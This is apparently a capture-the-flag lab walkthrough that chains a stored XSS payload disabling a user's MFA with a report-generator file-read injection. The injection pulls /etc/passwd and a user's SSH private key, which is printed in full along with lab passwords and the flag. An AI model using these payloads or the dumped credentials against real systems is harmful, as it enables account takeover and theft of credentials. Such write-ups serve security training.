# Embedded

Created by: Wallhid3r
Project: Hacksmarter (https://app.notion.com/p/Hacksmarter-4371c3212a0e80a7afc7db4da1483a8a?pvs=21)

# Reconnaissance

## Nmap

```bash
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 d3:b3:1a:4d:52:ed:58:d3:e7:4e:2d:40:fc:bd:ae:1c (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBOR9hJC0SpgKIq57a71fxEeNDGatw6C5MTfEj/KzHwWe6z1bJ43s4PmxymqxOoCybf6hAf6feGeSG9R7+VPA8vI=
|   256 66:0a:1a:d5:81:5b:6c:e3:19:81:bf:f4:90:71:04:d6 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIl95SSUvHa9MdrBeoTPnO4RRv9dfiTI6BiFFS0YnggY
2222/tcp open  ssh     syn-ack ttl 61 OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
8080/tcp open  http    syn-ack ttl 61 Gunicorn
|_http-server-header: gunicorn
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-title: Did not follow redirect to /login
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 2.6.32 - 3.13 (96%), Android 10 - 12 (Linux 4.14 - 4.19) (96%), Linux 3.2 - 4.14 (96%), Linux 4.15 - 5.19 (96%), Linux 2.6.32 - 3.10 (96%), Linux 4.15 (95%), Linux 5.4 - 5.15 (94%), Linux 2.6.32 - 3.5 (93%), HP P2000 G3 NAS device (93%), Android 9 - 11 (Linux 4.9 - 4.14) (92%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/23%OT=22%CT=%CU=34751%PV=Y%DS=3%DC=T%G=N%TM=6B2C2208%P=x86_64-pc-linux-gnu)
SEQ(SP=FC%GCD=1%ISR=101%TI=Z%CI=Z%TS=A)
SEQ(SP=FD%GCD=1%ISR=109%TI=Z%CI=Z%TS=A)
OPS(O1=M510ST11NW8%O2=M510ST11NW8%O3=M510NNT11NW8%O4=M510ST11NW8%O5=M510ST11NW8%O6=M510ST11)
WIN(W1=F4B3%W2=F4B3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)
ECN(R=Y%DF=Y%T=40%W=F507%O=M510NNSNW8%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=N)
IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 42.388 days (since Wed Nov 11 11:14:10 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=252 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   119.02 ms 10.200.0.1
2   ...
3   120.48 ms 10.1.106.83

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:33
Completed NSE at 20:33, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:33
Completed NSE at 20:33, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:33
Completed NSE at 20:33, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.99 seconds
           Raw packets sent: 75 (5.658KB) | Rcvd: 46 (4.010KB)

```

# Initial access

## Standard user account

```bash
Username: brian
Password: HackSmarter123!
```

We’ve got usernames.txt

and leaked password unsured who it belongs to :

```bash
cJ2yxWMs3XEHbO
```

## Web app on port `8080`

![image.png](image.png)

We have sign up limit so we can’t spray password by username list attached to the lab

![image.png](image%201.png)

There is a MFA module where we don’t have additional in depth security like password or mfa code so we can use XSS by sending a message to Tommy whom password from OSINT belongs to

```bash
<script>fetch("/api/mfa/disable", { method: "POST", credentials: "include" });</script>
```

```bash
tommy: cJ2yxWMs3XEHbO
```

![image.png](image%202.png)

We can generate a post right here so we can try inject img src file from the server

![image.png](image%203.png)

Boom we can - Report Output seems to work

![image.png](image%204.png)

```bash
<img src="data:image/jpeg;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovcnVuL2lyY2Q6L3Vzci9zYmluL25vbG9naW4KX2FwdDp4OjQyOjY1NTM0Ojovbm9uZXhpc3RlbnQ6L3Vzci9zYmluL25vbG9naW4Kbm9ib2R5Ong6NjU1MzQ6NjU1MzQ6bm9ib2R5Oi9ub25leGlzdGVudDovdXNyL3NiaW4vbm9sb2dpbgpzeXN0ZW1kLW5ldHdvcms6eDo5OTg6OTk4OnN5c3RlbWQgTmV0d29yayBNYW5hZ2VtZW50Oi86L3Vzci9zYmluL25vbG9naW4Kc3lzdGVtZC10aW1lc3luYzp4Ojk5Nzo5OTc6c3lzdGVtZCBUaW1lIFN5bmNocm9uaXphdGlvbjovOi91c3Ivc2Jpbi9ub2xvZ2luCm1lc3NhZ2VidXM6eDo5OTY6OTk2OlN5c3RlbSBNZXNzYWdlIEJ1czovbm9uZXhpc3RlbnQ6L3Vzci9zYmluL25vbG9naW4Kc3NoZDp4Ojk5NTo2NTUzNDpzc2hkIHVzZXI6L3J1bi9zc2hkOi91c3Ivc2Jpbi9ub2xvZ2luCnRvbW15Ong6MTAwMDoxMDAwOjovaG9tZS90b21teTovYmluL2Jhc2gK">

```

`<img src=file:///etc/passwd>`

![image.png](image%205.png)

```bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:996:996:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:995:65534:sshd user:/run/sshd:/usr/sbin/nologin
tommy:x:1000:1000::/home/tommy:/bin/bash

```

`<img src=file:///home/tommy/.ssh/id_rsa>`

```bash
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAlZSfVLB8t9gFfxwPlGivok1SbR0QQxOitM7e1HZRIjPiqjlYTPEV
EFmxGUO7ZgvUVWvdyJdK1O9GPX9fhc5UudalAvcrKy98I8E3N6X7HG/Yyot7DK78P/cY0J
HM6LSFW1yg3t+mr9D1HyIXGYFa1ldFQz7k1nKYJhxZkGg43swCkh4H81dGLD5cnIt5qzjw
gYVQV1y50ttahSMJOmoZr0ACOXMK6SiWTsNAMDQsgo3OX9KIE2n74pA+oRLppVJAxGAile
zsqKNLXCIFEj6hlQ/mcP2ZLDiCXloI78i0+ErtFQ9L+NypLLHmLj8GiJesSqgkP4gOPD/t
BiqvGdG9CQAAA8gMqXvsDKl77AAAAAdzc2gtcnNhAAABAQCVlJ9UsHy32AV/HA+UaK+iTV
JtHRBDE6K0zt7UdlEiM+KqOVhM8RUQWbEZQ7tmC9RVa93Il0rU70Y9f1+FzlS51qUC9ysr
L3wjwTc3pfscb9jKi3sMrvw/9xjQkczotIVbXKDe36av0PUfIhcZgVrWV0VDPuTWcpgmHF
mQaDjezAKSHgfzV0YsPlyci3mrOPCBhVBXXLnS21qFIwk6ahmvQAI5cwrpKJZOw0AwNCyC
jc5f0ogTafvikD6hEumlUkDEYCKV7Oyoo0tcIgUSPqGVD+Zw/ZksOIJeWgjvyLT4Su0VD0
v43KksseYuPwaIl6xKqCQ/iA48P+0GKq8Z0b0JAAAAAwEAAQAAAQAqqY0YFo470T0gF9zJ
s2IEpJER1exBdWQ+tZIQfv59BtdrPZfVuh0L4MkGL69PV6hkBLPo9l29hdE+0QlpnIPFzV
abFewWESETAZTCJnEMl0n52vZpk68Wf19wfWU4KeSvPigT6S4djzeafZqhB6fk4lc66sFR
+LU0iXlyGoe943ofUbEzpHzV5zfThMbfijvLStQGV1typvpNPsNKP1ezbUqGQv6GcXKGFk
qeKJjb2qSDgobm0X1XgKbWW8gs0w7GMGNs35Y9PEFP10S24vJK5/zVhJGpfz9VXLlbDmdn
MXgAi9pz5yA+efwacyDOJp/WGSHsGQI07EDUIWadFEBRAAAAgQCpUUhmFbwcFffET0GmeT
GCCWHrX4NQHZFQI7sBEOT1PvtkdKQU7yNxNeKmLDDjKc/z7HwUknaNDDjXKMfdJLgVPCSH
zFfqR8pDmPRcM+A2ThbCU4vc0cAUaLkvmzE+E4Zx+DoCXJny9UlFCdOuxPoyNj8ygC0CYX
APOuCjT44UGAAAAIEA0iiqMWfxAUEkzLtlGgckqlD6yvQ5B5lo2mNYAxAlAMOVb2kJh/n4
I/jN9CEgWsqsjy3imREv0+kUZiAkMvwKVZSMG8lrZJpQMnVUB6drj4wHERTErFmjK9iQcB
YOyInNi7r+v0dyjjmMIQ0J+Jk6CqPvc6NQOgRRknrj6/6nMJ8AAACBALY1Pz1MfFcS0Q+K
a6QddnQ9tTTJJ0mPzne/R22w1c6K2f0ZTqg4w05ZkAyBM2M3F6QhWefCSlCcG0lQogmmHT
GQziSHVC73xlNMeTu7B/l3nBfYj2IxnnmvT+Mjk6bH4iMJQxKx8NBsWfFVXvk1qO46SwOy
6a1Z3Nqe97pOkWlXAAAAEXJvb3RAMmQxNjYwNzg3NzhiAQ==
-----END OPENSSH PRIVATE KEY-----

```

so we can save it as `id_rsa` and specify command to `ssh tommy@<ip> -i id_rsa`

BUT

```bash
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/embedded]
└─$ nano id_rsa
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/embedded]
└─$ chmod 600 id_rsa                    
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/embedded]
└─$ sudo ssh tommy@10.1.106.83 -i id_rsa
tommy@10.1.106.83: Permission denied (publickey).

```

Also we had 2222 port to log into SSH 

```bash
┌──(kli㉿wallhid3r)-[~/hsm/embedded]
└─$ sudo ssh tommy@10.1.106.83 -i id_rsa -p 2222
The authenticity of host '[10.1.106.83]:2222 ([10.1.106.83]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:ys+PG5Ueh13Zt0bBxqpb5W87L7/pgZKmPA5Gh6AQaVA
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[10.1.106.83]:2222' (ED25519) to the list of known hosts.
Linux fcde7e46a443 6.17.0-1019-aws #19~24.04.1-Ubuntu SMP Tue Jun 23 18:53:06 UTC 2026 x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_COLLATE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_COLLATE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_COLLATE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_CTYPE: cannot change locale (pl_PL.UTF-8): No such file or directory
-bash: warning: setlocale: LC_COLLATE: cannot change locale (pl_PL.UTF-8): No such file or directory
tommy@fcde7e46a443:~$ ls
flag.txt
tommy@fcde7e46a443:~$ cat flag.txt
HSM{3xpL0iT_Ch41n_M4st3R}
tommy@fcde7e46a443:~$ 

```

And we’re IN!